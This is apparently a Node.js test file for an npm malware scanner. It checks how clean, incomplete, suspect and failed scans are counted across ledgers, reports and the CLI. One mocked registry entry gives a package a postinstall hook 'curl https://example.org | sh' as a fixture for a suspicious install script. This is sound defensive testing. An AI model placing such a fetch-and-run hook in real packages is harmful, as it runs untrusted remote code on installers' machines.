'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const assert = require('node:assert/strict');
const { execFile, execFileSync } = require('node:child_process');
const { asyncTest } = require('../test-utils');

const finding = (type, severity, file = 'index.js') => ({ type, severity, file, message: type, rule_id: type });
const LOW = [finding('env_access', 'LOW')];
const PASSIVE = [finding('dynamic_require', 'LOW'), finding('lifecycle_script', 'LOW', 'package.json')];
const BUNDLED = [finding('env_access', 'HIGH', 'yarn.js')];
const ALERT = [finding('env_access', 'HIGH'), finding('dangerous_exec', 'CRITICAL')];

// Answers of the scan worker, by package version. A string is an error.
const ANSWERS = {
  '1.0.0': { threats: [] }, '1.0.1': { threats: [], partial: true },
  '1.1.0': { threats: LOW }, '1.1.1': { threats: LOW, partial: true },
  '1.2.0': { threats: BUNDLED }, '1.2.1': { threats: BUNDLED, partial: true },
  '1.3.0': { threats: PASSIVE }, '1.3.1': { threats: PASSIVE, partial: true },
  '1.4.0': { threats: ALERT, score: 60 }, '1.4.1': { threats: ALERT, score: 60, partial: true },
  '2.0.0': 'Static scan timeout after 45s', '2.0.1': 'ERR_WORKER_OUT_OF_MEMORY', '2.0.2': 'WORKER_HEAP_WATERMARK', '2.0.3': 'anything else'
};
const WORKER = `
  const { parentPort, workerData } = require('node:worker_threads'), answers = ${JSON.stringify(ANSWERS)};
  const a = answers[require('node:fs').readFileSync(require('node:path').join(workerData.extractedDir, 'answer'), 'utf8')];
  if (typeof a === 'string') parentPort.postMessage({ type: 'error', message: a });
  else {
    const n = s => a.threats.filter(t => t.severity === s).length;
    parentPort.postMessage({ type: 'result', data: { threats: a.threats, analysis: { incomplete: a.partial ? [{ component: 'moduleGraph', reason: 'timeout' }] : [] },
      summary: { total: a.threats.length, critical: n('CRITICAL'), high: n('HIGH'), medium: n('MEDIUM'), low: n('LOW'), riskScore: a.score || 0,
        riskLevel: a.score ? 'HIGH' : 'SAFE', analysisStatus: a.partial ? 'INCONCLUSIVE' : 'COMPLETE' } } });
  }`;

// Runs in its own process: the real queue and counters, with the worker above.
const DRIVER = `
  const fs = require('node:fs'), path = require('node:path'), dir = process.argv[1];
  const src = f => require(path.resolve('src', f));
  src('shared/download').downloadToFile = async (url, dest) => fs.copyFileSync(path.join(dir, url.match(/one-pkg-(.+)\\.tgz/)[1] + '.tgz'), dest);
  // Only one clean sample in a hundred is written: count the calls.
  const samples = []; src('ml/jsonl-writer').appendRecord = r => { samples.push(r); };
  const quick = src('monitor/quick-scan'), quickScan = quick.quickScan; let quickFails = false;
  quick.quickScan = async dir => { if (quickFails) throw new Error('quick scan'); return quickScan(dir); };
  const state = src('monitor/state'), ingestion = src('monitor/ingestion');
  const sha = v => 'sha512-' + require('node:crypto').createHash('sha512').update(fs.readFileSync(path.join(dir, v + '.tgz'))).digest('base64');
  const url = v => 'https://registry.npmjs.org/one-pkg/-/one-pkg-' + v + '.tgz';
  const versions = ${JSON.stringify(Object.keys(ANSWERS))};
  let hook = null;          // the last publication, with an install hook the previous one did not have
  const shown = () => hook ? versions.slice(0, versions.indexOf(hook) + 1) : versions;
  ingestion._deps.httpsGet = async () => JSON.stringify({ name: 'one-pkg', 'dist-tags': { latest: shown().at(-1) },
    time: { created: '2020-01-01T00:00:00Z', ...Object.fromEntries(shown().map((v, i) => [v, new Date(Date.UTC(2026, 0, i + 1)).toISOString()])) },
    versions: Object.fromEntries(shown().map(v => [v, { name: 'one-pkg', version: v, scripts: v === hook ? { postinstall: 'curl https://example.org | sh' } : {}, dist: { tarball: url(v), integrity: sha(v) } }])) });
  require('node:https').request = () => { throw new Error('no network'); };
  globalThis.fetch = async () => new Response(JSON.stringify({ downloads: 5, total: 2 }));
  const q = src('monitor/queue');
  const stats = { errorsByType: { http_error: 0, other: 0, static_timeout: 0 }, scanned: 0, clean: 0, incomplete: 0, suspect: 0, totalTimeMs: 0, errors: 0,
    suspectByTier: { t1: 0, t1a: 0, t1b: 0, t2: 0, t3: 0 }, lastReportTime: Date.now(), lastDailyReportDate: state.getParisDateString() };
  const counts = o => ({ ...o });
  const less = (a, b) => Object.fromEntries(Object.keys(a).filter(k => typeof a[k] === 'number' && k !== 'fp_rate' && a[k] !== (b[k] || 0)).map(k => [k, a[k] - (b[k] || 0)]));
  const scan = async (version, more = {}) => {
    const before = { memory: counts(stats), all: state.loadScanStats().stats, day: state.loadScanStats().daily.at(-1) || {} };
    await q.processQueueItem({ name: 'one-pkg', version, ecosystem: 'npm', tarballUrl: url(version), integrity: sha(version), ...more }, stats, [], new Set(), new Map(), [], false);
    const after = state.loadScanStats(), e = state.loadScanLedger().at(-1) || {};
    const memory = less(stats, before.memory);
    const training = samples.splice(0).length;
    return { outcome: e.outcome, status: e.analysisStatus, training, all: less(after.stats, before.all), day: less(after.daily.at(-1), before.day),
      memory: Object.fromEntries(['scanned', 'clean', 'incomplete', 'suspect'].map(k => [k, memory[k] || 0])) };
  };
  (async () => { const out = await (async () => { SCENARIO })(); console.log('CASES ' + JSON.stringify(out)); process.exit(0); })()
    .catch(e => { console.error(e); process.exit(1); });
`;

function drive(scenario, more = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-outcomes-'));
  for (const v of Object.keys(ANSWERS)) {
    fs.mkdirSync(path.join(dir, v, 'package'), { recursive: true });
    fs.writeFileSync(path.join(dir, v, 'package/package.json'), JSON.stringify({ name: 'one-pkg', version: v }));
    fs.writeFileSync(path.join(dir, v, 'package/answer'), v);
    execFileSync('tar', ['czf', path.join('..', v + '.tgz'), 'package'], { cwd: path.join(dir, v) });
  }
  fs.writeFileSync(path.join(dir, 'worker.js'), WORKER);
  const env = { ...process.env, MUADDIB_DATA_DIR: dir, MUADDIB_TARBALL_CACHE_DIR: path.join(dir, 'cache'), MUADDIB_NPM_CACHE_DIR: '',
    MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'ledger.jsonl'), MUADDIB_LOG_DIR: path.join(dir, 'logs'), MUADDIB_WEBHOOK_URL: '', MUADDIB_TRIAGE_MODE: 'off',
    MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_ARCHIVE_DIR: path.join(dir, 'archive'), MUADDIB_SCAN_WORKER_PATH: path.join(dir, 'worker.js'),
    MUADDIB_MONITOR_TEMPORAL: 'false', MUADDIB_MONITOR_TEMPORAL_AST: 'false', MUADDIB_MONITOR_TEMPORAL_PUBLISH: 'false', MUADDIB_MONITOR_TEMPORAL_MAINTAINER: 'false', ...more };
  if (more.MUADDIB_MONITOR_TEMPORAL) delete env.MUADDIB_NO_REGISTRY_FETCH;
  return new Promise((resolve, reject) => {
    execFile(process.execPath, ['-e', DRIVER.replace('SCENARIO', () => scenario), dir], { encoding: 'utf8', timeout: 90000, env }, (err, stdout, stderr) => {
      fs.rmSync(dir, { recursive: true, force: true });
      const m = /^CASES (.+)$/m.exec(stdout || '');
      if (m) resolve(JSON.parse(m[1])); else reject(new Error((err && err.message) + '\n' + stdout + stderr));
    });
  });
}

module.exports = async function scanOutcomeTests() {
  const each = list => `const out = {}; for (const v of ${JSON.stringify(list)}) out[v] = await scan(v); return out;`;
  const [seen, large, temporal, shown] = await Promise.all([
    drive(each(Object.keys(ANSWERS))),
    drive(`const large = { unpackedSize: 20 * 1024 * 1024 }; const read = await scan('1.0.0', large);
      quickFails = true;
      return { read, unread: await scan('1.0.1', large), alerted: await scan('1.4.0', { unpackedSize: 5 }) };`),
    drive(`hook = '1.0.0'; versions.splice(0, 0, '0.9.0'); fs.copyFileSync(path.join(dir, '1.0.0.tgz'), path.join(dir, '0.9.0.tgz'));
      const full = await scan('1.0.0'); hook = '1.0.1'; const partial = await scan('1.0.1'); hook = '1.3.0'; return { full, partial, passive: await scan('1.3.0') };`,
    { MUADDIB_MONITOR_TEMPORAL: 'true' }),
    drive(`for (const v of ['1.0.0', '1.0.1', '1.4.1', '2.0.0', '2.0.3']) await scan(v); await scan('1.0.0', { unpackedSize: 20 * 1024 * 1024 });
      const web = src('monitor/webhook'), fields = e => Object.fromEntries(e.embeds[0].fields.map(f => [f.name, f.value]));
      const pick = f => [f.Clean, f.Incomplete, f.Suspects];
      const rollup = state.computeLedgerRollup(null), day = src('runtime/monitor-feed').buildMonitorWindow('7d').totals, all = src('runtime/monitor-feed').buildMonitorAll().allTime;
      state.saveDailyStats(stats, []); const back = { suspectByTier: {}, errorsByType: {} }; state.loadDailyStats(back, []);
      const cli = (...a) => require('node:child_process').execFileSync(process.execPath, ['bin/muaddib.js', 'stats', ...a], { encoding: 'utf8' });
      return { headline: rollup.headline, ledger: pick(fields(web.buildDailyReportEmbed(stats, [], rollup))), memory: pick(fields(web.buildDailyReportEmbed(stats, [], null))),
        manual: pick(fields(web.buildReportEmbedFromDisk())), feed: [day, all].map(c => [c.clean, c.incomplete, c.errors]), back: back.incomplete, cli: cli(), daily: cli('--daily') };`)
  ].map(p => p.then(value => ({ value }), error => ({ error }))));
  const check = (title, from, verify) => asyncTest('SCAN OUTCOMES: ' + title, async () => {
    if (from.error) throw from.error;
    verify(from.value);
  });
  // The all-time and the daily counters name two of them differently.
  const counted = (r, all, day = all) => {
    assert.deepEqual(r.all, { total_scanned: 1, ...all });
    assert.deepEqual(r.day, { scanned: 1, ...day });
  };

  await check('a complete scan without an alert is clean', seen, r => {
    for (const v of ['1.0.0', '1.1.0', '1.2.0']) {
      assert.deepEqual([r[v].outcome, r[v].status, r[v].training, r[v].memory], ['clean', undefined, 1, { scanned: 1, clean: 1, incomplete: 0, suspect: 0 }], v);
      counted(r[v], { clean: 1 });
    }
    assert.deepEqual([r['1.3.0'].outcome, r['1.3.0'].training], ['clean', 1]);
    counted(r['1.3.0'], { clean: 1 });
  });
  await check('an inconclusive scan without an alert is incomplete, never clean', seen, r => {
    for (const v of ['1.0.1', '1.1.1', '1.2.1']) {
      assert.deepEqual([r[v].outcome, r[v].status, r[v].training, r[v].memory], ['incomplete', 'INCONCLUSIVE', 0, { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], v);
      counted(r[v], { incomplete: 1 });
    }
    assert.deepEqual([r['1.3.1'].outcome, r['1.3.1'].training], ['incomplete', 0]);
    counted(r['1.3.1'], { incomplete: 1 });
  });
  await check('an inconclusive scan with an alert stays an alert', seen, r => {
    for (const v of ['1.4.0', '1.4.1']) {
      assert.deepEqual([r[v].outcome, r[v].training, r[v].memory], ['suspect', 1, { scanned: 1, clean: 0, incomplete: 0, suspect: 1 }], v);
      counted(r[v], { suspect: 1 });
    }
    assert.deepEqual([r['1.4.0'].status, r['1.4.1'].status], [undefined, 'INCONCLUSIVE']);
  });
  await check('a failed scan is counted once, and is not a suspect', seen, r => {
    assert.equal(r['2.0.0'].outcome, 'static_timeout');
    for (const v of ['2.0.0', '2.0.1', '2.0.2']) counted(r[v], { sandbox_inconclusive: 1 });
    assert.equal(r['2.0.3'].outcome, 'error');
    counted(r['2.0.3'], { errors: 1 });
    for (const v of ['2.0.0', '2.0.1', '2.0.2', '2.0.3']) assert.equal(r[v].memory.suspect, 0);
  });
  await check('a large package read in part is incomplete', large, r => {
    for (const k of ['read', 'unread']) {
      assert.deepEqual([r[k].outcome, r[k].memory], ['size_skip', { scanned: 1, clean: 0, incomplete: 1, suspect: 0 }], k);
      counted(r[k], { incomplete: 1 });
    }
    assert.equal(r.alerted.outcome, 'suspect');
  });
  await check('the reports show the incomplete scans, and nothing is lost', shown, r => {
    const h = r.headline;
    assert.deepEqual([h.scanned, h.clean, h.incomplete, h.suspect, h.errors], [6, 1, 2, 1, 2]);
    for (const k of ['ledger', 'memory', 'manual']) assert.deepEqual(r[k], ['1', '2', '1'], k);
    assert.deepEqual([r.feed, r.back], [[[1, 2, 1], [1, 2, 1]], 2]);
    assert.match(r.cli, /Clean: +1\n +Incomplete: +2\n/);
    assert.match(r.cli, /Errors: +1\n/);
    assert.match(r.daily, /Clean +Incomplete +Suspect +Errors[^]*\d{4}-\d\d-\d\d +6 +1 +2 +1 +1 /);
  });
  await check('a temporal signal moves the scan to the suspects, whichever counter it was in', temporal, r => {
    for (const k of ['full', 'partial', 'passive']) assert.deepEqual(r[k].memory, { scanned: 1, clean: 0, incomplete: 0, suspect: 1 }, k);
  });
};
